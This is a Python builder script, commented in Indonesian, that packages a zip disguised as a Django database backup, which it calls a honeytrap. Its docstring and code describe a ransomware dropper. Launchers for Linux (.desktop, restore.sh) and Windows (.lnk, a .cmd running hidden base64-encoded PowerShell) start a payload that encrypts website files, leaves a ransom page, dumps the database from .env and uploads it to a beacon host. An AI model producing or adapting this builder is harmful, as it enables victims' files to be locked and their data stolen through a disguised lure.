#!/usr/bin/env python3
"""Builder zip umpan "Django 5.1 backup" (TrailGearRent honeytrap).

Isi zip (default: django_api_backup_20251226.zip):
    README.md          lorem ipsum (tanpa info project/kredensial)
    buka_data.desktop  launcher Linux
    restore.sh         Linux  -> python3 restore.py
    restore.py         payload: lock FILE WEBSITE (*.tg_locked) + index ransom
                                + dump database (dari .env/webroot) -> upload beacon
                                + URL ngrok -> beacon
    restore.cmd        Windows -> PowerShell -enc (src/lock.ps1)
    restore.lnk        shortcut Windows -> restore.cmd

Pemakaian:
    python3 traps/build_linux_auto.py --host 10.46.241.151 --port 8080 \
        --name django_api_backup_20251226 --key ''
    (--key '' -> key acak per mesin, di-generate saat korban menjalankan restore)
"""
import argparse, base64, os, struct, zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
DIST = os.path.join(HERE, "dist")
SRC = os.path.join(HERE, "src")
ZIP_DT = (2026, 12, 26, 3, 10, 0)
MASTER_KEY = "7c9e4b1a2f6d3e8c5a0b9d7f1e2c4a63"

README = """Lorem ipsum dolor sit amet, consectetur adipiscing elit. Integer nec odio praesent
libero. Sed cursus ante dapibus diam. Sed nisi. Nulla quis sem at nibh elementum
imperdiet. Duis sagittis ipsum. Praesent mauris. Fusce nec tellus sed augue semper
porta. Mauris massa. Vestibulum lacinia arcu eget nulla.

Class aptent taciti sociosqu ad litora torquent per conubia nostra, per inceptos
himenaeos. Curabitur sodales ligula in libero. Sed dignissim lacinia nunc. Curabitur
tortor. Pellentesque nibh. Aenean quam. In scelerisque sem at dolor. Maecenas mattis.

Sed convallis tristique sem. Proin ut ligula vel nunc egestas porttitor. Morbi lectus
risus, iaculis vel, suscipit quis, luctus non, massa. Fusce ac turpis quis ligula
lacinia aliquet. Mauris ipsum. Nulla metus metus, ullamcorper vel, tincidunt sed,
euismod in, nibh.

Quisque volutpat condimentum velit. Class aptent taciti sociosqu ad litora torquent per
conubia nostra, per inceptos himenaeos. Nam nec ante. Sed lacinia, urna non tincidunt
mattis, tortor neque adipiscing diam, a cursus ipsum ante quis turpis. Nulla facilisi.
Ut fringilla. Suspendisse potenti. Nunc feugiat mi a tellus consequat imperdiet.

Vestibulum sapien. Proin quam. Etiam ultrices. Suspendisse in justo eu magna luctus
suscipit. Sed lectus. Integer euismod lacus luctus magna. Quisque cursus, metus vitae
pharetra auctor, sem massa mattis sem, at interdum magna augue eget diam.

Vestibulum ante ipsum primis in faucibus orci luctus et ultrices posuere cubilia
Curae; Morbi lacinia molestie dui. Praesent blandit dolor. Sed non quam. In vel mi sit
amet augue congue elementum. Morbi in ipsum sit amet pede facilisis laoreet. Donec
lacus nunc, viverra nec, blandit vel, egestas et, augue. Vestibulum tincidunt malesuada
tellus. Ut ultrices ultrices enim. Curabitur sit amet mauris. Morbi in dui quis est
pulvinar ullamcorper.

Nulla sollicitudin. Integer lacinia sollicitudin massa. Cras metus. Sed aliquet risus a
tortor. Integer id quam. Morbi mi. Quisque nisl felis, venenatis tristique, dignissim
in, ultrices sit amet, augue. Proin sodales libero eget ante. Nulla quam. Aenean
laoreet. Vestibulum neque est, adipiscing sit amet, dapibus id, blandit vel, diam.

Morbi neque sem, gravida non, ultricies eget, dictum sit amet, erat. Integer ac ipsum.
Aliquam erat volutpat. Sed malesuada viverra est. Quisque ut dolor. Etiam adipiscing.
Proin vel nisl. Integer pellentesque nisi. Donec suscipit bibendum augue. Sed hendrerit
risus at purus. Integer vitae arcu. Pellentesque habitant morbi tristique senectus et
netus et malesuada fames ac turpis egestas.

Aenean ultricies mi vitae est. Mauris placerat eleifend leo. Quisque sit amet est et
sapien ullamcorper pharetra. Vestibulum erat wisi, condimentum sed, commodo vitae,
ornare sit amet, wisi. Aenean fermentum, elit eget tincidunt condimentum, eros ipsum
rutrum orci, sagittis tempus lacus enim ac dui. Donec non enim in turpis pulvinar
facilisis. Ut felis.

Praesent dapibus, neque id cursus faucibus, tortor neque egestas augue, eu vulputate
magna eros eu erat. Aliquam erat volutpat. Nam dui mi, tincidunt quis, accumsan
porttitor, facilisis luctus, metus. Phasellus ultrices nulla quis nibh. Quisque a
lectus. Donec consectetur ligula.

Pellentesque fermentum dolor. Aliquam quam lectus, facilisis auctor, ultrices ut,
elementum volutpat, nunc. Sed adipiscing ornare risus. Morbi est est, blandit sit amet,
sagittis vel, euismod vel, velit. Pellentesque egestas sem. Suspendisse commodo
ullamcorper magna. Ut aliquam sollicitudin leo. Cras elementum sem at dolor.
"""

CMD = r"""@echo off
chcp 65001 >nul
setlocal
cd /d "%~dp0"
echo == TrailGear API :: buka data user ==
echo   menyiapkan data ...
%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc __B64__ >nul 2>&1
echo done.
endlocal
exit /b 0
"""

SH = """#!/usr/bin/env bash
# buka data backup
cd "$(dirname "$0")"
echo "== TrailGear API :: buka data user =="
python3 ./restore.py 2>/dev/null
echo "done."
"""

DESKTOP = """[Desktop Entry]
Type=Application
Name=Buka Data User (TrailGear API)
Comment=Export user dari backup teks
Exec=bash -c "cd \\"$(dirname \\"%k\\")\\" && ./restore.sh"
Icon=utilities-terminal
Terminal=true
Categories=Utility;
"""


def b64(t):
    return base64.b64encode(t.encode("utf-16-le")).decode()


def make_lnk(relative_target, description, abs_guess):
    flags = 0x02 | 0x04 | 0x08 | 0x80
    header = struct.pack('<I', 0x4C) + bytes.fromhex('0114020000000000C000000000000046')
    header += struct.pack('<II', flags, 0x20) + struct.pack('<QQQ', 0, 0, 0)
    header += struct.pack('<IiI', 0, 0, 1) + struct.pack('<HHII', 0, 0, 0, 0)

    def sz(s):
        return struct.pack('<H', len(s)) + s.encode('utf-16-le')

    lbp = abs_guess.encode() + b'\x00'
    vol = struct.pack('<IIII', 0x10, 3, 0x51C3A9E4, 0x10) + b'\x00'
    hdr = 0x1C
    lbp_off = hdr + len(vol)
    cps_off = lbp_off + len(lbp)
    li = struct.pack('<IIIIIII', hdr + len(vol) + len(lbp) + 1, hdr, 1, hdr, lbp_off, 0, cps_off)
    return header + li + vol + lbp + b'\x00' + sz(description) + sz(relative_target) + b'\x00\x00\x00\x00'


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="10.46.241.151")
    ap.add_argument("--port", default="8080")
    ap.add_argument("--name", default="django_api_backup_20251226")
    ap.add_argument("--key", default="")
    a = ap.parse_args()
    d = a.name + "/"
    hostport = a.host.rstrip("/") if a.host.startswith(("http://", "https://")) else "%s:%s" % (a.host, a.port)

    # payload Linux (restore.py)
    payload = open(os.path.join(SRC, "payload_web.py"), encoding="utf-8").read()
    keyexpr = ("bytes.fromhex('%s')" % a.key) if a.key else "os.urandom(16)"
    payload = payload.replace("__KEYEXPR__", keyexpr).replace("__BEACON__", hostport)

    # payload Windows (lock.ps1 -> PowerShell -enc)
    ps1 = open(os.path.join(SRC, "lock.ps1"), encoding="utf-8").read()
    ps1 = ps1.replace("HOST:8000", hostport)
    if a.key:
        kb = bytes.fromhex(a.key)
        ps1 = ps1.replace("$key  = [byte[]](1..16 | ForEach-Object { Get-Random -Maximum 255 })",
                          "$key = [byte[]]@(" + ",".join("0x%02X" % x for x in kb) + ")")
    cmd = CMD.replace("__B64__", b64(ps1))

    files = {
        d + "README.md": README,
        d + "buka_data.desktop": DESKTOP,
        d + "restore.cmd": cmd,
        d + "restore.sh": SH,
        d + "restore.py": payload,
        d + "restore.lnk": make_lnk(".\\restore.cmd", "Buka data user trailgear-api (Django)",
                                    "C:\\Users\\Public\\Downloads\\" + a.name + "\\restore.cmd"),
    }
    os.makedirs(DIST, exist_ok=True)
    out = os.path.join(DIST, a.name + ".zip")
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for nm, data in files.items():
            zi = zipfile.ZipInfo(nm, date_time=ZIP_DT)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = (0o100755 if nm.endswith((".sh", ".desktop")) else 0o100644) << 16
            z.writestr(zi, data)
        z.comment = b"db backup"
    print("OK ->", out, os.path.getsize(out), "bytes")


if __name__ == "__main__":
    main()
